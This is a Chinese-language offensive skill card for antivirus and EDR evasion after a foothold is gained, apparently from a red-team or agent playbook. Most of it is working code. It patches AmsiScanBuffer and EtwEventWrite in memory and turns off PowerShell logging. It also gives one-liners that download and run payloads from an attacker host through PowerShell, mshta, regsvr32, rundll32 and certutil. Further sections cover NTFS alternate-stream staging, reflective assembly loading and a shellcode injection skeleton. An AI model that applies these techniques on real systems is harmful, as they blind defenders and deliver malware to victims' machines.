---
name: av-edr-evasion
aliases: ["马落地就被删了", "回连是0但网络通的", "fltmc里一排杀软驱动", "AMSI那层怎么过"]
description: >-
  马被查杀。触发：落地即被删、`MpCmdRun` 退出码 2、PowerShell 报
  "This script contains malicious content and has been blocked by your antivirus software"、
  文件字节没变但进程起不来、回连 0 而网络是通的、`fltmc filters` 里有一排厂商驱动。
  产出：先用 AV oracle 判定「过没过」（三态，不许把不确定当干净），再过 AMSI / ETW / 无文件 / 内存加载四条主线。
group: postexp
chain_stage: ⑪ 拿权后
absorbed:
  - av-oracle-harness（三态 oracle 与「没有结果 ≠ 干净」纪律）
  - edr-bypass-re（认产品 / 扫特征 / 清特征 / 落地验四刀）
  - evasion-technique-integrate（7 类免杀技术与整合流程）
  - anti-sandbox 的沙箱特征段
version: 1.0.0
---
# 免杀与 EDR 对抗
## 一、触发信号
- 落地即被删：文件消失、`MpCmdRun -Scan` 退出码 **2**、`Get-MpThreatDetection` 出现 `Quarantine`
- PowerShell 报 `This script contains malicious content and has been blocked by your antivirus software`（AMSI 命中）
- 进程起来又被 kill，文件还在（内存扫描命中，不是文件特征）
- 命令行里出现 `AmsiScanBuffer` / `mimikatz` / `Invoke-Mimikatz` 立刻失败
- 回连 **0**，但 `curl http://<VPS>` 是通的（被拦，不是没网）
- 产品指纹：`Get-Service` 命中 `CSFalconService` `SentinelAgent` `xagt` `ekrn` `HipsDaemon` `360tray`；`fltmc filters` 有厂商过滤驱动
- 样本哈希在 VT 上是 `40+/70` 检出；`Get-MpComputerStatus` 的 `AntivirusSignatureLastUpdated` 比今天早（说明定义旧）
## 二、判据（先判「过没过」，再判「为什么没过」）
| 级别 | 判定条件（门槛写死） | 记什么 |
|---|---|---|
| `confirmed-clean` | 引擎**跑完** **且** 结果**可读** **且** 威胁数 **0**：`MpCmdRun -Scan` 退出码 0 **且** 输出里有 `found no threats` 之类结论行 **且** `Get-MpThreatDetection` 在扫描时间窗内 0 条 | 「这个引擎这个定义版本没检出」 |
| `confirmed-infected` | 引擎给出威胁名（`Trojan:Win32/Wacatac.B!ml`、`HackTool:...`），或文件被隔离，或执行后回连 0 且进程被杀 | 威胁名 + 处置动作 |
| `unknown`（**不许折成 clean**） | 扫描超时 / 结果走 `ScanCache` 不可读 / 云沙箱 `pending` / `certutil` 报 `downloaded` 但文件不在 / 引擎进程没真正处理文件 | 只能重测并继续记 unknown |
| `false-positive-clean` | 「双击没弹窗」「扫描任务显示已完成」「`RealTimeProtectionEnabled=True` 所以应该没事」「历史扫描日志里没有」——四条都不是判定 | 记排除原因 |
硬门槛：**任何一次判 clean 必须有引擎自己的结论行**（`found no threats` / `no viruses` / `scan finished`）。没有这一行，一律 `unknown`。
## 三、命令
### 3.1 先做 oracle（不先判定就改，等于闭眼改）
```powershell
# Defender 本地引擎：先更新定义，否则测的是 3 天前的特征 = 假 clean
& "$env:ProgramFiles\Windows Defender\MpCmdRun.exe" -SignatureUpdate
& "$env:ProgramFiles\Windows Defender\MpCmdRun.exe" -Scan -ScanType 3 -File "C:\Users\Public\s.exe"
"exit=$LASTEXITCODE"          # 0=无威胁  2=检出
$t = (Get-Date).AddMinutes(-5)                                    # 只取时间窗内的检测记录
Get-MpThreatDetection | Where-Object { $_.InitialDetectionTime -gt $t } | Format-Table ThreatID,Resources,ActionSuccess -Auto
Get-MpComputerStatus | Format-Table AMServiceEnabled,RealTimeProtectionEnabled,AntivirusSignatureVersion,AntivirusSignatureLastUpdated -Auto
```
```bash
# Linux 侧等价：本地引擎 + 云端多引擎
clamscan -r --infected --no-summary /tmp/samples/
sha256sum sample.bin
curl -s -H "x-apikey: $VT_KEY" "https://www.virustotal.com/api/v3/files/$(sha256sum sample.bin | cut -d' ' -f1)" | jq '.data.attributes.last_analysis_stats'
```
### 3.2 认产品（改哪里取决于对手是谁）
```powershell
Get-CimInstance -Namespace root\SecurityCenter2 -ClassName AntiVirusProduct | Format-Table displayName,productState,pathToSignedProductExe -Auto
Get-Service | Where-Object { $_.Name -match 'CSFalcon|Sentinel|Cylance|xagt|ekrn|HipsDaemon|360|QQPCMgr|Sophos' } | Format-Table Name,DisplayName,Status -Auto
Get-MpPreference | Format-List ExclusionPath,ExclusionProcess,DisableRealtimeMonitoring
fltmc filters                                  # 文件过滤驱动，EDR 的落点都在这（本节命令都在 <TARGET> 上执行）
driverquery /v | findstr /i "falcon sentinel cylance"
```
```bash
systemctl list-units --type=service | grep -Ei 'falcon|sentinel|carbon|crowdstrike|osquery|wazuh|clam'
ps -eo pid,comm | grep -Ei 'falcon|sentinel|osquery|wazuh|clamd'
```
### 3.3 主线 A：AMSI（让脚本引擎不再举报自己）
```powershell
Add-Type -TypeDefinition @'
using System; using System.Runtime.InteropServices;
public class M {
 [DllImport("kernel32",SetLastError=true)] public static extern IntPtr GetModuleHandle(string n);
 [DllImport("kernel32",SetLastError=true)] public static extern IntPtr GetProcAddress(IntPtr h,string n);
 [DllImport("kernel32",SetLastError=true)] public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint np,out uint op);
}
'@
$h = [M]::GetModuleHandle("amsi.dll"); if (-not $h) { throw "amsi.dll 未加载（这个宿主不吃 AMSI）" }
$p = [M]::GetProcAddress($h, "AmsiScanBuffer")
$op = 0; [void][M]::VirtualProtect($p, [UIntPtr]6, 0x40, [ref]$op)
$patch = [byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3)     # mov eax,E_INVALIDARG ; ret
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $p, $patch.Length)
[void][M]::VirtualProtect($p, [UIntPtr]6, $op, [ref]$op)
"amsi-patched"
```
只对**当前进程**生效；子进程要各自 patch，或改用不加载 AMSI 的宿主（见 3.5）。
### 3.4 主线 B：ETW（让 .NET/PS 的遥测不出去）
```powershell
$h = [M]::GetModuleHandle("ntdll.dll"); $p = [M]::GetProcAddress($h, "EtwEventWrite")
$op = 0; [void][M]::VirtualProtect($p, [UIntPtr]1, 0x40, [ref]$op)
[System.Runtime.InteropServices.Marshal]::WriteByte($p, 0xC3)          # ret
[void][M]::VirtualProtect($p, [UIntPtr]1, $op, [ref]$op)
"etw-off"
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 0 /f
wevtutil sl Microsoft-Windows-PowerShell/Operational /e:false
# 回滚
wevtutil sl Microsoft-Windows-PowerShell/Operational /e:true
reg delete "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /f
```
### 3.5 主线 C：无文件（载荷不进磁盘）
```bat
powershell -nop -w hidden -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://<VPS>/a.ps1')"
powershell -nop -w hidden -enc <BASE64_UTF16LE>          :: 命令行明文特征消失，4688 仍有 -enc
mshta http://<VPS>/a.hta                                 :: 白名单宿主，不加载 .NET，绕开大部分 AMSI 钩子
regsvr32 /s /n /u /i:http://<VPS>/a.sct scrobj.dll
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WScript.Shell").Run("powershell -nop -c iwr http://<VPS>/s -UseB|iex")
type payload.b64 > C:\ProgramData:cache.b64              :: NTFS 备用数据流
for /f %i in (C:\ProgramData:cache.b64) do @powershell -nop -enc %i
certutil -urlcache -split -f http://<VPS>/s.exe C:\ProgramData\s.exe    :: 先测，Defender 对 certutil+http 有定点规则
```
### 3.6 主线 D：内存加载（成为可执行但从不落地）
```powershell
$b = [Convert]::FromBase64String((New-Object Net.WebClient).DownloadString('http://<VPS>/p.b64'))
[System.Reflection.Assembly]::Load($b) | Out-Null        # 有 AMSI 钩子 → 先做 3.3
# .NET → shellcode 用 Donut；DLL → shellcode 用 sRDI
```
```c
/* inject.c 骨架：RW → 写 → RX → 执行（不要一步 RWX，RWX 是特征） */
#include <windows.h>
int main(void) {
    unsigned char sc[] = { 0x90 };
    LPVOID p = VirtualAlloc(NULL, sizeof(sc), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!p) return 1;
    memcpy(p, sc, sizeof(sc));
    DWORD old = 0;
    if (!VirtualProtect(p, sizeof(sc), PAGE_EXECUTE_READ, &old)) return 1;
    ((void (*)(void))p)();
    return 0;
}
```
### 3.7 特征清理（四条主线之外，最便宜的那一刀）
```bash
strings -a -n 5 s.exe | grep -iE 'meterpreter|beacon|cobalt|sliver|psexec|mimikatz|\.pdb|C:\\\\Users\\\\'
xxd -l 64 s.exe | head -4                       # UPX 头 = 4D 5A ... 555058，直接被杀
strip -s --strip-all s.exe                     # 换掉编译期硬编码：profile 名、节点名、UA、端口，别用官方默认值
```
### 3.8 迭代闭环（每改一版必须重判）
`sha256sum ./s_v3.exe` 记哈希 → Defender oracle 记退出码与结论行 → 云端多引擎记检出数 → 落地执行记回连 yes/no；三态写表（infected / clean_known / unknown），unknown 一律重测，不许折成 clean。
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| AV 过了但回连 0 | 先按边界卡测出网，再谈通道 | `host-identity-boundary` → `tunnel-c2` |
| 过 AV、进程被 kill（内存扫描） | 换间接 syscall / 无文件加载 | 本卡 3.6 + `memory-shell-implant` |
| 只有 AMSI 拦（.ps1 被拦） | 换白名单宿主，绕开 PowerShell | 本卡 3.5 |
| 落盘必被删 | 全内存（3.5 / 3.6） | 本卡 |
| `fltmc filters` 有厂商驱动 | LOLBin + 短生命周期 + 不落地 | 本卡 3.5 + 3.6 |
| 需要长期活着 | 先解决驻留，再解决免杀 | `linux-persistence` / `windows-persistence` |
| 全被拦、无回连 | 转 Web 层驻留 | `memory-shell-implant` |
| 要降低整体噪声预算 | 限速 / 分散基础设施 | `opsec-hygiene` |
## 五、常见假阴性
1. **`MpCmdRun` 退出码 0 但定义是 3 天前的**：测的是旧特征库，等于没测。先 `-SignatureUpdate` 再扫。
2. **`Get-MpThreatDetection` 空就当干净**：它只记**已处置**的威胁；隔离失败的、仅告警的、实时保护拦下未落库的都不在里面。
3. **云沙箱 `pending` 等到超时按 clean 处理**：纯假阴性。`pending` 只能是 `unknown`，必须重提或换引擎。
4. **只在一台机器上测**：同一样本在 A 机（Defender）过、B 机（360+火绒）秒删——产品不同结论不可迁移，至少两台不同产品。
5. **只测落地不测执行**：文件能写进去 ≠ 执行时不被内存扫描 kill。判定必须包含「执行后有没有回连」。
6. **32 位载荷在 64 位系统上**：AMSI/ETW patch 打在 WOW64 的 ntdll 上，看似成功，主进程日志照旧。
7. **回连 0 就当「免杀失败」**：先怀疑出站 443 被封。先测出网（`host-identity-boundary`），别把网络问题算成免杀问题。
8. **历史扫描日志报 clean**：某些产品对新文件会给误导性 `clean`；判定只来自即时引擎调用，日志只进 `reference` 字段。
## 六、清理与留痕
- oracle 阶段本身会留痕：`MpCmdRun` 写 `Microsoft-Windows-Windows Defender/Operational`（1116/1117），`clamscan` 写 `clamav` 日志。这是**你自己的检测记录**，报告里要说明「做过本地引擎验证」。
- 样本统一放 `C:\Users\Public\` 或 `/tmp/`，每版测完立刻 `del /f /q` / `shred -u -n 3`。
- 被隔离的样本在 `C:\ProgramData\Microsoft\Windows Defender\Quarantine`，取不回来；报告写「已隔离」，不写「已删除」——两者对取证方的意义完全不同。
- AMSI/ETW 的 patch 只活在当前进程，进程退即消失，不用清；但 `ScriptBlockLogging=0` 这类注册表改动**必须回滚**并记录回滚时间。
- 每版的「哈希 + oracle 三态 + 回连结果」落成一张表，这张表就是交付证据；只写「免杀成功」等于没交付。
- 样本本体不进任何仓库；攻击机上的样本目录收工前清空。
## 七、与相邻卡分工
本卡只管「落地/执行被查杀」这一段判定与改造；服务端进程内驻留归 `memory-shell-implant`，通道与回连归 `tunnel-c2`，落地后要长期活着归 `linux-persistence` / `windows-persistence`，整体噪声与基础设施分离归 `opsec-hygiene`。
